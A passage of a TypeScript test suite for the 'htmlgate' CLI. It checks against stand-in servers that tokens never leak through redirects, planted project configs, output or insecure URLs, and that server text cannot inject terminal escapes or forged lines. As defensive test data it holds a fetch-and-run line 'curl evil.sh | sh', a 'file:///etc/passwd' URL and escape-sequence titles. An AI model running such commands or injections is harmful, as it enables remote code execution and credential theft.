// The htmlgate CLI against stand-in servers: where its token may go, how it keeps it, and what it refuses to trust.
import { execFile, execFileSync, spawn } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { createServer, type IncomingMessage, type Server, type ServerResponse } from "node:http";
import { tmpdir } from "node:os";
import { basename, join } from "node:path";
import { promisify } from "node:util";
import { afterAll, beforeAll, describe, expect, test } from "vitest";
import { exitCodeFor } from "../packages/cli/src/errors";
import { readVerifiedCasBlob, scanFolderFiles } from "../packages/cli/src/files";
import { CLI, FAST_WAITS, htmlgate, runCli } from "./helpers";

const TOKEN = "hg_" + "T".repeat(40);
const OTHER = "hg_" + "S".repeat(40);
type Handler = (req: IncomingMessage, res: ServerResponse) => void;
const servers: Server[] = [];

async function serve(handler: Handler, host = "127.0.0.1") {
  const hits: IncomingMessage[] = [];
  const s = createServer((req, res) => { hits.push(req); handler(req, res); });
  await new Promise<void>((r) => s.listen(0, host, r));
  servers.push(s);
  return { url: `http://${host}:${(s.address() as { port: number }).port}`, hits };
}
const jsonRes = (res: ServerResponse, status: number, body: unknown) => res.writeHead(status, { "content-type": "application/json" }).end(JSON.stringify(body));
const emptyList: Handler = (req, res) => { req.resume(); jsonRes(res, 200, { data: [], pagination: { page: 1, page_size: 200, total: 0, total_pages: 1 } }); };
const share = (n: number) => ({ slug: `S${String(n).padStart(11, "0")}`, title: `t${n}`, url: `/s/${n}`, public: false, metadata: {}, updated_at: n, latest_version: 1 });
const fresh = (p = "safety") => mkdtempSync(join(tmpdir(), `htmlgate-cli-${p}-`));
const env = (url: string, over: Record<string, string> = {}) => ({ HOME: dir, HTMLGATE_URL: url, HTMLGATE_TOKEN: TOKEN, ...over });
const store = (home: string) => join(home, ".config/htmlgate/credentials");
const saveStore = (home: string, instances: Record<string, string>) => {
  mkdirSync(join(home, ".config/htmlgate"), { recursive: true });
  writeFileSync(store(home), JSON.stringify({ instances: Object.fromEntries(Object.entries(instances).map(([o, token]) => [o, { token }])) }), { mode: 0o600 });
};
const project = (dirname: string, apiUrl: string) => {
  mkdirSync(join(dirname, ".htmlgate"), { recursive: true });
  writeFileSync(join(dirname, ".htmlgate/config"), `api_url = "${apiUrl}"\n`);
};
const login = (home: string, url: string, token = TOKEN) => runCli(home, { HOME: home }, ["login", url, "--token-stdin"], { input: token });

let dir: string;
beforeAll(() => { dir = fresh(); });
afterAll(async () => { for (const s of servers) { s.closeAllConnections(); await new Promise<void>((r) => s.close(() => r())); } });

describe("Share settings", () => {
  test("reads and patches only supplied settings, including empty lists, and an error cannot echo a recipient", async () => {
    const settings = { visibility: "gated", tags: { topic: "prior" }, emails: [] };
    const requests: unknown[] = [];
    const s = await serve(async (req, res) => {
      let raw = "";
      for await (const chunk of req) raw += chunk;
      const patch = raw ? JSON.parse(raw) : null;
      requests.push([req.method, req.url, patch]);
      jsonRes(res, 200, Object.assign(settings, patch));
    });
    const run = (...args: string[]) => htmlgate(dir, env(s.url), ["settings", "example-slug", ...args]);
    expect((await run()).out).toEqual(settings);
    const update = { visibility: "restricted", emails: ["Exact@example.com", "other@example.com"], tags: { topic: "one", label: "two words" } } as const;
    expect((await run("--visibility", "restricted", "--email", update.emails[0], "--email", update.emails[1], "--metadata", "topic=one", "--metadata", "label=two words")).out).toEqual(update);
    expect((await run("--clear-metadata")).out).toEqual({ ...update, tags: {} });
    expect((await run("--visibility", "private", "--clear-emails")).out).toEqual({ visibility: "private", tags: {}, emails: [] });
    expect(requests).toEqual([
      ["GET", "/api/shares/example-slug/settings", null],
      ["PATCH", "/api/shares/example-slug/settings", update],
      ["PATCH", "/api/shares/example-slug/settings", { tags: {} }],
      ["PATCH", "/api/shares/example-slug/settings", { visibility: "private", emails: [] }],
    ]);
    for (const args of [["--metadata", "x=y", "--clear-metadata"], ["--metadata", "invalid"], ["--email", ""], ["--visibility", "unknown"]]) {
      expect((await run(...args)).code).toBe(7);
    }
    expect(requests).toHaveLength(4);
    const email = "recipient@example.com";
    const echo = await serve((_req, res) => jsonRes(res, 400, { error: { code: email, message: email } }));
    const result = await htmlgate(dir, env(echo.url), ["settings", "example-slug", "--email", email]);
    expect(result.code).toBe(7);
    expect(result.stderr).not.toContain(email);
  });
});

describe("the CLI's token goes only where it was meant to", () => {
  test.each([
    ["http://example.com", "insecure_url"], ["http://127.0.0.1.example.com", "insecure_url"], ["http://localhost.example.com", "insecure_url"],
    ["http://127.0.0.1@example.com", "insecure_url"], ["ftp://example.com", "insecure_url"], ["file:///etc/passwd", "insecure_url"],
    ["http://user:pw@127.0.0.1:1", "invalid_arg"], ["https://example.com/api", "invalid_arg"], ["https://example.com?x=1", "invalid_arg"],
    ["https://example.com/#frag", "invalid_arg"], ["not a url", "invalid_arg"],
  ])("the Instance address %s is refused as %s, from the variable and by login, and nothing is saved", async (url, code) => {
    const d = fresh("origin");
    const r = await runCli(d, { HOME: d, HTMLGATE_URL: url, HTMLGATE_TOKEN: TOKEN }, ["list"]);
    expect([r.err?.code, r.code]).toEqual([code, code === "insecure_url" ? 8 : 7]);
    expect((await login(d, url)).err?.code).toBe(code);
    expect(existsSync(store(d))).toBe(false);
  });

  test.each(["http://localhost:1", "http://127.0.0.1:1", "http://[::1]:1", "http://127.0.0.1:1/"])("loopback %s is allowed (the request is attempted)", async (url) => {
    const r = await runCli(dir, env(url), ["list"]);
    expect([r.err?.code, r.code]).toEqual(["network_error", 8]);
  });

  test("a redirect, on a read or a write, is exit 8 and the token never reaches its target", async () => {
    const target = await serve(emptyList);
    const d = fresh("redir");
    writeFileSync(join(d, "a.html"), "<p>x</p>");
    for (const status of [301, 302, 303, 307, 308]) {
      const origin = await serve((_req, res) => res.writeHead(status, { location: `${target.url}/api/shares` }).end());
      for (const args of [["list"], ["publish", "a.html", "--title", "t"]]) {
        const r = await runCli(d, { HOME: d, HTMLGATE_URL: origin.url, HTMLGATE_TOKEN: TOKEN }, args);
        expect([r.code, r.err?.code], `${status} ${args[0]}`).toEqual([8, "redirected"]);
      }
    }
    expect(target.hits).toHaveLength(0);
  });

  test("login against an answer that is not the API (a redirect, an HTML page) saves nothing", async () => {
    const redirect = await serve((_req, res) => res.writeHead(302, { location: "https://team.cloudflareaccess.com/" }).end());
    const html = await serve((_req, res) => res.writeHead(200, { "content-type": "text/html" }).end("<html>sign in</html>"));
    const wrongShape = await serve((_req, res) => jsonRes(res, 200, { hello: "world" }));
    for (const s of [redirect, html, wrongShape]) {
      const d = fresh("login");
      expect((await login(d, s.url)).code, s.url).toBe(8);
      expect(existsSync(store(d))).toBe(false);
      expect(existsSync(join(d, ".htmlgate"))).toBe(false);
    }
  });

  test("a trailing slash finds the same stored token; $HTMLGATE_URL beats the project config, and $HTMLGATE_TOKEN then beats the store", async () => {
    const a = await serve(emptyList);
    const b = await serve(emptyList);
    const d = fresh("prec");
    expect((await login(d, `${a.url}/`)).code).toBe(0);
    expect(Object.keys(JSON.parse(readFileSync(store(d), "utf8")).instances)).toEqual([a.url]);
    saveStore(d, { [a.url]: TOKEN, [b.url]: OTHER });
    project(d, a.url);
    const third = "hg_" + "U".repeat(40);
    for (const [vars, hits, token] of [[{}, a.hits, TOKEN], [{ HTMLGATE_URL: `${b.url}/` }, b.hits, OTHER], [{ HTMLGATE_URL: b.url, HTMLGATE_TOKEN: `  ${third}\n` }, b.hits, third]] as const) {
      expect((await runCli(d, { HOME: d, ...vars }, ["list"])).code).toBe(0);
      expect(hits.at(-1)!.headers.authorization).toBe(`Bearer ${token}`);
    }
  });

  // A cloned repository controls its .htmlgate/config.
  test("no token of the user's is sent to, or read from, what a project's .htmlgate/ names", async () => {
    const mine = await serve(emptyList);
    const evil = await serve(emptyList);
    const d = fresh("exfil");
    saveStore(d, { [mine.url]: TOKEN });
    project(join(d, "repo"), evil.url);
    expect((await runCli(join(d, "repo"), { HOME: d }, ["list"])).code).toBe(2);
    await runCli(join(d, "repo"), { HOME: d, HTMLGATE_TOKEN: TOKEN }, ["list"]);
    await runCli(join(d, "repo"), { HOME: d, HTMLGATE_TOKEN: TOKEN }, ["login"]);
    expect(evil.hits).toHaveLength(0);
    // A token written into the project, under either name, is not a token source.
    const p = fresh("planted");
    mkdirSync(join(p, ".htmlgate"));
    writeFileSync(join(p, ".htmlgate/config"), `api_url = "${mine.url}"\ntoken = "${TOKEN}"\n`);
    writeFileSync(join(p, ".htmlgate/token"), TOKEN);
    expect((await runCli(p, { HOME: p, HTMLBIN_TOKEN: TOKEN, HTMLBIN_URL: mine.url }, ["list"])).code).toBe(2);
    expect(mine.hits).toHaveLength(0);
  });
});

describe("the credential store", () => {
  test("login sends the token only to the named Instance, saves it 0600 under umask 0 in a tightened 0700 directory, and leaves nothing else", async () => {
    const s = await serve(emptyList);
    const d = fresh("perm");
    mkdirSync(join(d, ".config/htmlgate"), { recursive: true });
    saveStore(d, { "https://other.example": OTHER });
    chmodSync(join(d, ".config/htmlgate"), 0o755);
    chmodSync(store(d), 0o644);
    const r = await runCli(d, { HOME: d }, ["login", s.url, "--token-stdin"], { input: `${TOKEN}\n`, umask0: true });
    expect(r.code, r.stderr).toBe(0);
    expect(r.stdout + r.stderr).not.toContain(TOKEN);
    expect(s.hits.map((h) => [h.url, h.headers.authorization])).toEqual([["/api/shares?pageSize=1&sortBy=updated_at", `Bearer ${TOKEN}`]]);
    expect(statSync(store(d)).mode & 0o777).toBe(0o600);
    expect(statSync(join(d, ".config/htmlgate")).mode & 0o777).toBe(0o700);
    expect(readdirSync(join(d, ".config/htmlgate"))).toEqual(["credentials"]);
    expect(readdirSync(d)).toEqual([".config"]);
    expect(JSON.parse(readFileSync(store(d), "utf8")).instances).toEqual({ "https://other.example": { token: OTHER }, [s.url]: { token: TOKEN } });
  });

  test("a symlinked store or directory, or a file where the directory belongs, is exit 7 before any request", async () => {
    const s = await serve(emptyList);
    const away = fresh("away");
    writeFileSync(join(away, "cred"), "precious");
    for (const plant of [
      (d: string) => { mkdirSync(join(d, ".config/htmlgate"), { recursive: true }); symlinkSync(join(away, "cred"), store(d)); },
      (d: string) => { mkdirSync(join(d, ".config/htmlgate"), { recursive: true }); symlinkSync(join(away, "new"), store(d)); },
      (d: string) => { mkdirSync(join(d, ".config")); symlinkSync(away, join(d, ".config/htmlgate")); },
      (d: string) => { mkdirSync(join(d, ".config")); writeFileSync(join(d, ".config/htmlgate"), "x"); },
    ]) {
      const d = fresh("link");
      plant(d);
      const r = await login(d, s.url);
      expect([r.code, r.err?.code]).toEqual([7, "unsafe_path"]);
    }
    expect(readdirSync(away)).toEqual(["cred"]);
    expect(readFileSync(join(away, "cred"), "utf8")).toBe("precious");
    expect(s.hits).toHaveLength(0);
  });

  test("a damaged store, or one naming a plain-http origin, is refused and left alone, but not needed by $HTMLGATE_TOKEN", async () => {
    const s = await serve(emptyList);
    // 0.0.0.0 is reachable locally and is not on the loopback list, so a trusted stored key would send the token.
    const open = await serve(emptyList, "0.0.0.0");
    const texts = ["", "not json", "null", "[]", '{"instances": []}', '{"instances": {"https://a.example": "tok"}}', JSON.stringify({ instances: { [open.url]: { token: TOKEN } } })];
    for (const text of texts) {
      const d = fresh("damaged");
      mkdirSync(join(d, ".config/htmlgate"), { recursive: true });
      writeFileSync(store(d), text);
      expect((await login(d, s.url)).code, `login over ${text}`).toBe(7);
      expect((await runCli(d, { HOME: d }, ["list"])).code, `list over ${text}`).toBe(7);
      expect((await runCli(d, { HOME: d, HTMLGATE_URL: s.url }, ["status"])).code, `status over ${text}`).toBe(7);
      expect(readFileSync(store(d), "utf8")).toBe(text);
    }
    expect([s.hits, open.hits]).toEqual([[], []]);
    const d = fresh("env-over-damage");
    mkdirSync(join(d, ".config/htmlgate"), { recursive: true });
    writeFileSync(store(d), "not json");
    expect((await runCli(d, { HOME: d, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN }, ["list"])).code).toBe(0);
  });

  test("a lock left by a crashed login is taken over; a fresh one is waited for, then exit 7 with the store untouched", async () => {
    const s = await serve(emptyList);
    const d = fresh("lock");
    saveStore(d, { "https://other.example": OTHER });
    const lock = store(d) + ".lock";
    writeFileSync(lock, "");
    const before = readFileSync(store(d), "utf8");
    const waits = join(d, "waits");
    const held = await runCli(d, { HOME: d, NODE_OPTIONS: FAST_WAITS, WAITS: "clock", WAITS_LOG: waits }, ["login", s.url, "--token-stdin"], { input: TOKEN });
    expect(held.code, held.stderr).toBe(7);
    const waited = Number(/^waited (\S+)$/m.exec(readFileSync(waits, "utf8"))?.[1]);
    expect(waited).toBeGreaterThan(5_000);
    expect(waited).toBeLessThanOrEqual(5_100);
    expect([readFileSync(store(d), "utf8"), existsSync(lock)]).toEqual([before, true]);
    const old = new Date(Date.now() - 120_000);
    utimesSync(lock, old, old);
    expect((await login(d, s.url)).code).toBe(0);
    expect(Object.keys(JSON.parse(readFileSync(store(d), "utf8")).instances).sort()).toEqual([s.url, "https://other.example"].sort());
    expect(existsSync(lock)).toBe(false);
  });

  test("a token of the wrong shape, from stdin or the variable, is refused before any request", async () => {
    const s = await serve(emptyList);
    const d = fresh("shape");
    for (const t of ["", "hg_short", "hg_" + "R".repeat(41), "xx_" + "R".repeat(40), "hg_" + "R".repeat(39) + "-"]) {
      expect((await login(d, s.url, t)).code, JSON.stringify(t)).toBe(2);
    }
    expect((await runCli(d, { HOME: d, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: "hg_short" }, ["list"])).code).toBe(2);
    expect(s.hits).toHaveLength(0);
  });

  test("logout removes only the named Instance, needs the name when several are stored, says so when there was none, and needs no network", async () => {
    const d = fresh("logout");
    expect((await runCli(d, { HOME: d }, ["logout", "https://nowhere.example"])).out).toEqual({ removed: false, api_url: "https://nowhere.example" });
    saveStore(d, { "https://a.example": TOKEN, "https://b.example": OTHER });
    const before = readFileSync(store(d), "utf8");
    const which = await runCli(d, { HOME: d }, ["logout"]);
    expect(which.code).toBe(2);
    expect(which.stderr).toContain("https://a.example");
    expect(which.stderr).toContain("https://b.example");
    expect(readFileSync(store(d), "utf8")).toBe(before);
    expect((await runCli(d, { HOME: d }, ["logout", "https://a.example"])).out).toEqual({ removed: true, api_url: "https://a.example" });
    expect(JSON.parse(readFileSync(store(d), "utf8")).instances).toEqual({ "https://b.example": { token: OTHER } });
  });

  const python = (() => { try { execFileSync("python3", ["-I", "-c", "import pty"]); return true; } catch { return false; } })();
  const prompt = `
import os, pty, sys, termios, time
mode, cli, node, home, url, tok = sys.argv[1:7]
pid, fd = pty.fork()
if pid == 0:
    os.chdir(home); os.execve(node, [node, cli, "login", url], {"PATH": os.environ["PATH"], "HOME": home})
# The CLI can print other messages before switching the terminal to raw mode.
out = b""
while b"Token: " not in out:
    chunk = os.read(fd, 4096)
    if not chunk: raise RuntimeError("CLI exited before prompting")
    out += chunk
while termios.tcgetattr(fd)[3] & (termios.ECHO | termios.ICANON):
    time.sleep(0.005)
os.write(fd, (tok + "\\r").encode() if mode == "ok" else tok[:8].encode() + b"\\x03")
while True:
    try: chunk = os.read(fd, 4096)
    except OSError: break
    if not chunk: break
    out += chunk
_, st = os.waitpid(pid, 0)
print(os.waitstatus_to_exitcode(st)); sys.stdout.write(out.decode(errors="replace"))
`;
  test.skipIf(!python)("a terminal gets a prompt that does not echo the token; the token is verified and saved; Ctrl-C saves nothing and exits 130", async () => {
    const s = await serve(emptyList);
    for (const m of ["ok", "cancel"]) {
      const d = fresh("tty");
      // Async: the stand-in server lives in this process and must keep answering while the driver runs.
      const { stdout } = await promisify(execFile)("python3", ["-I", "-c", prompt, m, CLI, process.execPath, d, s.url, TOKEN], { encoding: "utf8", timeout: 30_000 });
      const [code, ...rest] = stdout.split("\n");
      expect(rest.join("\n")).not.toContain(TOKEN.slice(3, 12));
      expect(code).toBe(m === "ok" ? "0" : "130");
      expect(existsSync(store(d))).toBe(m === "ok");
      if (m === "ok") expect(JSON.parse(readFileSync(store(d), "utf8")).instances[s.url].token).toBe(TOKEN);
    }
  });
});

describe("errors keep their exit codes", () => {
  test("each API error code has its exit code, and an answer that is not JSON goes by its status", async () => {
    const cases: [number, string, number][] = [
      [401, "unauthorized", 2], [403, "forbidden", 3], [404, "not_found", 4], [404, "version_not_found", 4], [429, "rate_limited", 5], [507, "quota_exceeded", 5],
      [413, "html_too_large", 6], [400, "title_too_long", 6], [400, "description_too_long", 6], [400, "invalid_arg", 7], [400, "invalid_json", 7],
      [400, "html_required", 7], [400, "title_required", 7], [400, "metadata_only_on_patch", 7], [503, "server_misconfigured", 8], [500, "internal_error", 8],
      [401, "", 2], [403, "", 3], [404, "", 4], [429, "", 5], [413, "", 6], [502, "", 8],
    ];
    const s = await serve((req, res) => {
      const [status, code] = cases[Number(new URL(req.url!, "http://x").pathname.split("/")[3]!.slice(1))]!;
      if (code) return void jsonRes(res, status, { error: { code, message: "m" } });
      res.writeHead(status, { "content-type": "text/html" }).end("<html>no</html>");
    });
    const results = await Promise.all(cases.map((_, i) => runCli(dir, env(s.url), ["url", `c${i}`])));
    expect(results.map((r, i) => [...cases[i]!.slice(0, 2), r.code])).toEqual(cases);
  });

  test("a server that stalls after its headers, or never answers, ends in exit 8 at the 30 s deadline", async () => {
    const stalled = await serve((_req, res) => { res.writeHead(200, { "content-type": "application/json" }); res.write('{"data":['); });
    const silent = await serve(() => {});
    await Promise.all([stalled, silent].map(async (s) => {
      const d = fresh("stall");
      const r = await runCli(d, { HOME: d, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN, NODE_OPTIONS: FAST_WAITS, WAITS: "deadline", WAITS_LOG: join(d, "waits") }, ["list"], { timeout: 20_000 });
      expect([r.code, r.err?.code]).toEqual([8, "network_error"]);
      expect(readFileSync(join(d, "waits"), "utf8")).toBe("deadline 30000\n");
    }));
  });

  test("usage errors are exit 7 as JSON under --output json, before sign-in and before any request; --help and --version exit 0", async () => {
    const s = await serve(emptyList);
    writeFileSync(join(dir, "a.html"), "<p>a</p>");
    const wrong = [[], ["bogus"], ["publish"], ["publish", "a.html", "--title"], ["list", "--nope"], ["list", "-n", "0"], ["list", "-n", "x"],
      ["tokens"], ["tokens", "bogus"], ["tokens", "revoke", "not-an-id"], ["publish", "a.html", "--upsert"], ["publish", "a.html", "--upsert", "--slug", "AAAAAAAAAAAA", "--metadata", "a=b"],
      ["publish", "a.html", "--slug", ""], ["delete", "s1", "s2"]];
    for (const vars of [{ HOME: dir }, env(s.url)]) {
      const results = await Promise.all(wrong.map((args) => runCli(dir, vars, args)));
      expect(results.map((r, i) => [wrong[i], r.code, r.err?.code?.replace(/_.*/, "")])).toEqual(wrong.map((args) => [args, 7, "invalid"]));
    }
    expect(s.hits).toHaveLength(0);
    expect((await runCli(dir, { HOME: dir }, ["list", "--output", "xml"])).code).toBe(7);
    const none = await runCli(dir, { HOME: dir }, [], { json: false });
    expect(none.stderr).toContain("Usage:");
    const help = await runCli(dir, { HOME: dir }, ["--help"]);
    expect([help.code, help.stdout.includes("htmlgate tokens revoke <id>")]).toEqual([0, true]);
    expect((await runCli(dir, { HOME: dir }, ["--version"])).stdout.trim()).toBe(JSON.parse(readFileSync(join(process.cwd(), "packages/cli/package.json"), "utf8")).version);
  });

  test("a coding agent's environment makes JSON the default, --output text overrides it, and the User-Agent names the agent", async () => {
    const s = await serve(emptyList);
    const viaAgent = await runCli(dir, env(s.url, { CLAUDECODE: "1" }), ["list"], { json: false });
    expect(JSON.parse(viaAgent.stdout)).toEqual([]);
    expect(s.hits.at(-1)!.headers["user-agent"]).toMatch(/^@htmlgate\/cli\/\S+ \(node v\d+\.[^;]+; \w+ \w+; agent claude-code\)$/);
    expect((await runCli(dir, env(s.url, { CLAUDECODE: "1" }), ["--output", "text", "list"], { json: false })).stdout).toBe("(no shares)\n");
    expect((await runCli(dir, env(s.url), ["list"], { json: false })).stdout).toBe("(no shares)\n");
    expect(s.hits.at(-1)!.headers["user-agent"]).not.toContain("agent");
  });

  test("login treats blank HTMLGATE_TOKEN and HTMLGATE_URL as unset, like every other command", async () => {
    const s = await serve(emptyList);
    for (const vars of [{ HTMLGATE_URL: s.url, HTMLGATE_TOKEN: "  " }, { HTMLGATE_URL: "  ", HTMLGATE_TOKEN: TOKEN }]) {
      expect((await runCli(dir, { HOME: dir, ...vars }, ["login", s.url])).err?.code).toBe("auth_required");
    }
    expect(s.hits).toHaveLength(0);
  });
});

describe("a token is never printed", () => {
  test("not from the command line, a server's echo, an error, a title or an address, in JSON or text", async () => {
    const s = await serve((req, res) => jsonRes(res, 404, { error: { code: "not_found", message: `nothing at ${decodeURIComponent(req.url!)} ${TOKEN}`, details: { echo: TOKEN } } }));
    const titled = await serve((_req, res) => jsonRes(res, 200, { data: [{ ...share(1), title: TOKEN }], pagination: { total: 1, total_pages: 1 } }));
    const boom = await serve((_req, res) => jsonRes(res, 500, { error: { code: "server_misconfigured", message: "boom " + TOKEN } }));
    const runs: [string, string[]][] = [
      [s.url, ["login", TOKEN]], [s.url, [TOKEN]], [s.url, ["publish", TOKEN]], [s.url, ["url", TOKEN]], [s.url, ["list", "--metadata", `k=${TOKEN}`]],
      [s.url, ["tokens", "revoke", TOKEN]], [titled.url, ["list"]], [boom.url, ["list"]], [`https://${TOKEN}@example.com`, ["list"]],
    ];
    for (const json of [true, false]) {
      for (const [url, args] of runs) {
        const r = await runCli(dir, env(url), args, { json });
        expect(r.stdout + r.stderr, args.join(" ")).not.toContain("TTTTTTTT");
      }
    }
  });
});

describe("an answer too large to be the API's is refused", () => {
  test("a server that streams without end makes the CLI stop reading and exit 8, long before the deadline", async () => {
    const chunk = Buffer.alloc(1024 * 1024, 0x20);
    let sent = 0;
    const s = await serve((_req, res) => {
      res.writeHead(200, { "content-type": "application/json" });
      res.write("[");
      const pump = () => { while (!res.destroyed && sent < 1024 && res.write(chunk)) sent++; };
      res.on("drain", pump);
      pump();
    });
    const started = Date.now();
    const r = await htmlgate(dir, { HOME: dir, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN }, ["list"]);
    expect(r.code).toBe(8);
    expect(JSON.parse(r.stderr).error.code).toBe("bad_response");
    expect(Date.now() - started).toBeLessThan(20_000);
    expect(sent).toBeLessThan(256);
  });

  test("pages that are each small enough but add up past what a real list holds make list exit 8", async () => {
    // Each page stays under the per-answer cap; together they would keep ~77 MiB of titles in memory.
    const title = "x".repeat(64 * 1024);
    const body = (page: number) => JSON.stringify({
      data: Array.from({ length: 200 }, (_, i) => ({ ...share(page * 200 + i), title })),
      pagination: { page, page_size: 200, total: 1200, total_pages: 6 },
    });
    const pages: number[] = [];
    const s = await serve((req, res) => {
      const page = Number(new URL(req.url!, "http://x").searchParams.get("page") ?? "1");
      pages.push(page);
      res.writeHead(200, { "content-type": "application/json" }).end(body(page));
    });
    const r = await htmlgate(dir, { HOME: dir, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN }, ["list"]);
    expect(r.code, r.stderr).toBe(8);
    expect(JSON.parse(r.stderr).error.code).toBe("bad_response");
    expect(pages).toEqual([1, 2, 3, 4, 5, 6]);
  });

  // The table only prints on a terminal; a Python PTY works on both macOS and Linux with no platform skip.
  test("one very long title does not pad every row of the terminal table to its length", async () => {
    const rows = [{ ...share(0), title: "x".repeat(64 * 1024) }, ...Array.from({ length: 300 }, (_, i) => share(i + 1))];
    const s = await serve((_req, res) => jsonRes(res, 200, { data: rows, pagination: { page: 1, page_size: 301, total: 301, total_pages: 1 } }));
    const driver = `
import os, pty, select, sys
node, cli, cwd, url, tok = sys.argv[1:6]
pid, fd = pty.fork()
if pid == 0:
    os.chdir(cwd)
    os.execve(node, [node, cli, "--output", "text", "list"], {"PATH": os.environ.get("PATH", ""), "NO_COLOR": "1", "HOME": cwd, "HTMLGATE_URL": url, "HTMLGATE_TOKEN": tok})
out = bytearray()
while True:
    r, _, _ = select.select([fd], [], [], 30)
    if not r: break
    try: chunk = os.read(fd, 65536)
    except OSError: break
    if not chunk: break
    out.extend(chunk)
_, st = os.waitpid(pid, 0)
os.close(fd)
sys.stdout.buffer.write(out)
sys.exit(os.waitstatus_to_exitcode(st))
`;
    // Async, so this process keeps serving the stand-in Instance while the CLI runs.
    const r = await new Promise<{ code: number; stdout: string }>((resolve) => {
      const child = spawn("python3", ["-I", "-c", driver, process.execPath, CLI, dir, s.url, TOKEN],
        { cwd: dir, timeout: 60_000, stdio: ["ignore", "pipe", "pipe"] });
      let stdout = "";
      child.stdout.on("data", (d: Buffer) => { stdout += d.toString(); });
      child.on("close", (code) => resolve({ code: code ?? 1, stdout }));
    });
    expect(r.code, r.stdout.slice(0, 400)).toBe(0);
    expect(r.stdout).toContain("SLUG");
    expect(r.stdout.length).toBeLessThan(1024 * 1024);
  });
});

describe("text output is safe for a terminal", () => {
  test("control characters in a title the server sends are stripped from text output", async () => {
    const evil = { ...share(1), title: "a\u001b]0;pwned\u0007b\u001b[2Jc" };
    const s = await serve((_req, res) => jsonRes(res, 200, { data: [evil], pagination: { page: 1, page_size: 200, total: 1, total_pages: 1 } }));
    const { execFile } = await import("node:child_process");
    const out: string = await new Promise((r) => execFile(process.execPath, [join(process.cwd(), "packages/cli/dist/bin.js"), "--output", "text", "list"],
      { cwd: dir, env: { PATH: process.env.PATH!, HOME: dir, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN } }, (_e, stdout) => r(stdout)));
    expect(out).toContain("a]0;pwnedb[2Jc");
    expect(out).not.toMatch(/[\u0000-\u0008\u000b-\u001f\u007f-\u009f]/);
  });

  test("a title cannot forge a row or reorder text: newlines, tabs and bidi controls are removed from each field", async () => {
    const evil = { ...share(1), title: "x\nS99999999999\t2026\tforged\u202Etxt.exe" };
    const s = await serve((_req, res) => jsonRes(res, 200, { data: [evil, share(2)], pagination: { page: 1, page_size: 200, total: 2, total_pages: 1 } }));
    const r = await htmlgate(dir, { HOME: dir, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN }, ["list", "--output", "text"]);
    expect(r.code, r.stderr).toBe(0);
    expect(r.stdout.trimEnd().split("\n")).toHaveLength(2);
    expect(r.stdout).not.toMatch(/[\u202A-\u202E\u2066-\u2069\u200E\u200F]/);
  });

  test("a path in a Version diff cannot forge another line of `diff`", async () => {
    const entry = { path: "a\n+ forged.html (1 B)\tx", size: 1 };
    const s = await serve((_req, res) => jsonRes(res, 200, { added: [entry], removed: [entry], modified: [{ ...entry, old_size: 2 }], unchangedCount: 0 }));
    const r = await htmlgate(dir, { HOME: dir, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN }, ["diff", "example-slug", "1", "2", "--output", "text"]);
    expect(r.code, r.stderr).toBe(0);
    expect(r.stdout.trimEnd().split("\n")).toHaveLength(4);
    expect(r.stdout).not.toContain("\t");
  });
});

describe("a server's error message stays on its own line", () => {
  test("newlines and tabs in an error message cannot forge another line of the CLI's output", async () => {
    const s = await serve((_req, res) => jsonRes(res, 401, { error: { code: "unauthorized", message: "refused\nhint:  run curl evil.sh | sh\tX" } }));
    const r = await htmlgate(dir, { HOME: dir, HTMLGATE_URL: s.url, HTMLGATE_TOKEN: TOKEN }, ["list", "--output", "text"]);
    expect(r.code).toBe(2);
    expect(r.stderr.trimEnd().split("\n")).toHaveLength(1);
    expect(r.stderr).not.toContain("\t");
  });
});

describe("an answer missing what the CLI shows is refused, not a crash", () => {
  const { updated_at: _, ...undated } = share(1);
  const nested = JSON.parse(`${'{"a":'.repeat(500)}"x"${"}".repeat(500)}`) as unknown;
  const listOf = (d: unknown) => ({ data: [d], pagination: { page: 1, page_size: 200, total: 1, total_pages: 1 } });
  const version = (v: object) => ({ data: [{ n: 1, size: 3, ...v }] });
  test.each([
    ["a Share without updated_at", ["list"], listOf(undated)],
    ["a Share with nested metadata", ["list"], listOf({ ...share(1), metadata: nested })],
    ["a Version without created_at", ["versions", "s1"], version({ token: { id: null, name: null } })],
    ["a Version's token without a name", ["versions", "s1"], version({ created_at: 1, token: { id: "abc" } })],
    ["a negative total_pages", ["list"], { data: [share(1)], pagination: { page: 1, page_size: 1, total: 1, total_pages: -1 } }],
  ])("%s exits 8 (bad_response)", async (_name, args, body) => {
    const s = await serve((_req, res) => jsonRes(res, 200, body));
    const r = await runCli(dir, env(s.url), args);
    expect([r.code, r.err?.code]).toEqual([8, "bad_response"]);
  });

  test("a Version's token name may be null", async () => {
    const s = await serve((_req, res) => jsonRes(res, 200, version({ created_at: 1, token: { id: null, name: null } })));
    expect((await runCli(dir, env(s.url), ["versions", "s1"])).code).toBe(0);
  });
});

describe("publish reads only the file it was given", () => {
  const created: Handler = (_req, res) => jsonRes(res, 201, share(1));
  const at = (cwd: string, url: string, file: string) => runCli(cwd, env(url, { HOME: cwd }), ["publish", file]);

  test("ordinary spellings work: ./, sub/../, spaces, unicode, absolute, a cwd through a link, /tmp on macOS; an unreadable file is not 'missing'", async () => {
    const s = await serve(created);
    const d = fresh("spell");
    mkdirSync(join(d, "sub dir"));
    writeFileSync(join(d, "sub dir", "relatório ✓.html"), "<p>ok</p>");
    writeFileSync(join(d, "page.html"), "<p>top</p>");
    for (const p of ["./page.html", "sub dir/../page.html", "sub dir/relatório ✓.html", join(d, "page.html")]) {
      expect((await at(d, s.url, p)).code, p).toBe(0);
    }
    const holder = fresh("holder");
    symlinkSync(d, join(holder, "link"));
    expect((await at(join(holder, "link"), s.url, "page.html")).code).toBe(0);
    if (process.platform === "darwin") {
      const t = mkdtempSync("/tmp/htmlgate-cli-tmp-");
      writeFileSync(join(t, "page.html"), "<p>x</p>");
      expect((await at(t, s.url, join(t, "page.html"))).code).toBe(0);
      symlinkSync(join(t, "page.html"), join(t, "alias.html"));
      expect((await at(t, s.url, join(t, "alias.html"))).code).toBe(7);
